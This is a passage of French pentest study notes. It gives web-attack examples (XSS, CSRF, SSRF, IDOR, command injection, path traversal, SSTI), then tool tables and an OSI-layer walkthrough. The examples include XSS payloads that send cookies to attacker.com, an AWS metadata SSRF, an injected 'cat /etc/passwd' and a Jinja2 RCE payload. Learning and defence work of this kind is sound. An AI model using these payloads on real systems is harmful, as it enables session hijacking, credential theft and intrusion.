<!-- Reflected XSS dans un paramètre de recherche -->
https://target.com/search?q=<script>document.location='http://attacker.com/?c='+document.cookie</script>

<!-- Stored XSS dans un champ commentaire -->
<img src=x onerror="fetch('http://attacker.com/'+document.cookie)">
```

**CSRF (Cross-Site Request Forgery)**

```html
<!-- Page piège hébergée par l'attaquant -->
<img src="https://bank.com/transfer?amount=1000&to=mon_compte" width="0" height="0">
<!-- Si la victime est connectée à bank.com et visite cette page → le virement est effectué -->
```

**SSRF (Server-Side Request Forgery)**

```
Paramètre vulnérable : https://target.com/fetch?url=https://example.com
Injection SSRF : https://target.com/fetch?url=http://169.254.169.254/latest/meta-data/
→ Accès aux métadonnées AWS EC2 → vol de credentials IAM
```

**IDOR (Insecure Direct Object Reference)**

```
Ma facture : GET /invoices/10042
Facture d'un autre : GET /invoices/10041
→ Si le serveur ne vérifie pas que 10041 m'appartient → accès non autorisé
```

**Command Injection**

```
Formulaire de ping : POST /ping  body: ip=8.8.8.8
Injection : ip=8.8.8.8; cat /etc/passwd
Code serveur : system("ping -c 1 " + ip) → ping -c 1 8.8.8.8; cat /etc/passwd
```

**Path Traversal**

```
https://target.com/download?file=rapport.pdf
https://target.com/download?file=../../../../etc/passwd
https://target.com/download?file=..%2F..%2F..%2Fetc%2Fpasswd  ← encodé URL
```

**Server-Side Template Injection (SSTI)**

```
Paramètre : name={{7*7}}
Réponse : Bonjour 49 !
→ Le template a évalué l'expression → escalade vers RCE

Payload Jinja2 (Python/Flask) pour RCE :
{{config.__class__.__init__.__globals__['os'].popen('id').read()}}
```

### Outils

| Outil | Usage |
|---|---|
| Burp Suite | Proxy HTTP, scanner, fuzzer, decoder |
| SQLmap | Automatise la détection et exploitation SQLi |
| OWASP ZAP | Alternative open source à Burp |
| ffuf | Fuzzing de répertoires, paramètres, vhosts |
| gobuster | Brute force de répertoires et sous-domaines |
| nikto | Scanner de vulnérabilités web (léger) |
| Subfinder / Amass | Énumération de sous-domaines |
| hydra | Brute force de formulaires HTTP, SSH, FTP |

---

## 10. Le voyage d'un paquet HTTP — les 7 couches en action

Ce que je fais mentalement à chaque fois que je dois situer une attaque ou comprendre ce qui se passe sur le réseau.

```
ÉMISSION (côté client — les couches descendent de 7 à 1)

C7 Application  : mon navigateur construit la requête HTTP
                  GET /login HTTP/1.1
                  Host: target.com

C6 Présentation : handshake TLS avec target.com
                  → échange de certificats, dérivation des clés de session
                  → la requête HTTP est chiffrée

C5 Session      : une session TCP est maintenue (keepalive)
                  → les cookies de session voyagent dans les headers

C4 Transport    : TCP découpe la requête en segments
                  → source port : 54832 (éphémère)
                  → destination port : 443
                  → numéros de séquence attribués

C3 Réseau       : chaque segment est encapsulé dans un paquet IP
                  → Source IP : 192.168.1.42
                  → Destination IP : 93.184.216.34
                  → TTL : 64

C2 Liaison      : les paquets IP sont encapsulés dans des trames Ethernet
                  → Destination MAC : celui de ma box (gateway)

C1 Physique     : les trames sont converties en signal électrique sur le câble
                  → ou en ondes radio si je suis en Wi-Fi


RÉCEPTION (côté serveur — les couches montent de 1 à 7)

C1 → signal reçu sur l'interface réseau, bits lus
C2 → trame Ethernet lue, MAC destination vérifiée, header Ethernet enlevé
C3 → paquet IP lu, IP destination vérifiée, TTL décrémenté, header IP enlevé
C4 → segment TCP lu, port 443 identifié, segments réassemblés, ACK envoyé
C5 → session TLS/TCP active identifiée
C6 → TLS déchiffré avec la clé de session → requête HTTP en clair
C7 → requête HTTP traitée : URL vérifiée, logique métier exécutée

→ Le serveur génère une réponse HTTP
→ Tout repart dans l'autre sens
```

### Où Burp Suite s'insère dans ce flux

```
Mon navigateur
    ↓ (HTTPS — Burp est déclaré comme proxy)
Burp Suite [127.0.0.1:8080]
    ↓ C6 : Burp déchiffre TLS (grâce à son CA installé dans mon navigateur)
    ↓ C7 : je vois la requête HTTP en clair, je peux la modifier
    ↓ C6 : Burp rechiffre avec son propre TLS vers le vrai serveur
    ↓ C4→C1 : le trafic part vers internet normalement
Serveur cible
```

---

## 11. Mapping couches / outils pentest

| Couche | Outils principaux | Techniques |
|---|---|---|
| C7 Application | Burp Suite, SQLmap, ffuf, OWASP ZAP | SQLi, XSS, CSRF, SSRF, IDOR, SSTI |
| C6 Présentation | testssl.sh, sslstrip, Burp | Downgrade TLS, SSL stripping, cert forgery |
| C5 Session | Responder, CrackMapExec, Impacket | Pass-the-Hash, SMB relay, NTLM capture |
| C4 Transport | nmap, netcat, hping3, masscan | Port scan, SYN flood, TCP hijacking |
| C3 Réseau | nmap, Scapy, hping3, traceroute | IP spoofing, ICMP mapping, TTL fingerprint |
| C2 Liaison | arpspoof, Bettercap, ettercap, aircrack-ng | ARP spoofing, MitM, MAC flooding |
| C1 Physique | HackRF, Flipper Zero, Rubber Ducky | Physical tap, rogue hardware, RF interception |

---

## 12. Mémo rapide

```
OSI en une phrase par couche :

C1 Physique     → "Des bits sur un câble ou dans l'air"
C2 Liaison      → "Des trames entre deux machines du même réseau (MAC)"
C3 Réseau       → "Des paquets routés entre réseaux différents (IP)"
C4 Transport    → "Des segments fiables (TCP) ou rapides (UDP), avec des ports"
C5 Session      → "Une conversation maintenue dans le temps (SMB, NetBIOS)"
C6 Présentation → "Des données encodées, compressées, chiffrées (TLS, Base64)"
C7 Application  → "Ce que j'utilise directement (HTTP, DNS, SSH)"
```

```
Moyen mnémotechnique anglais (de C7 à C1) :
"All People Seem To Need Data Processing"
All       = Application
People    = Presentation
Seem      = Session
To        = Transport
Need      = Network
Data      = Data Link
Processing = Physical
```

```
Réflexe pentest par symptôme :

Erreur 500 sur une requête modifiée   → C7 → SQLi ou Template Injection potentielle
Port fermé sur nmap mais service actif → C4 → firewall UDP ou TCP filtering
Certificat invalide                   → C6 → TLS mal configuré, vérifier avec testssl.sh
Hash NTLM capturé sur le réseau       → C5 → SMB relay ou Pass-the-Hash
Tout le trafic LAN visible            → C2 → ARP spoofing ou mode promiscuous actif
Ping qui ne répond pas                → C3 → ICMP bloqué, tenter nmap -Pn
```

---

## Références

* [OWASP Testing Guide v4](https://owasp.org/www-project-web-security-testing-guide/)
* [PortSwigger Web Security Academy](https://portswigger.net/web-security)
* [TryHackMe — Pre-Security Path](https://tryhackme.com/path/outline/presecurity)
* [nmap Reference Guide](https://nmap.org/book/man.html)
* [RFC 793 — TCP](https://tools.ietf.org/html/rfc793)
* [RFC 791 — IP](https://tools.ietf.org/html/rfc791)
* [RFC 8446 — TLS 1.3](https://tools.ietf.org/html/rfc8446)
* [HackTricks — Network Services Pentesting](https://book.hacktricks.xyz/network-services-pentesting)


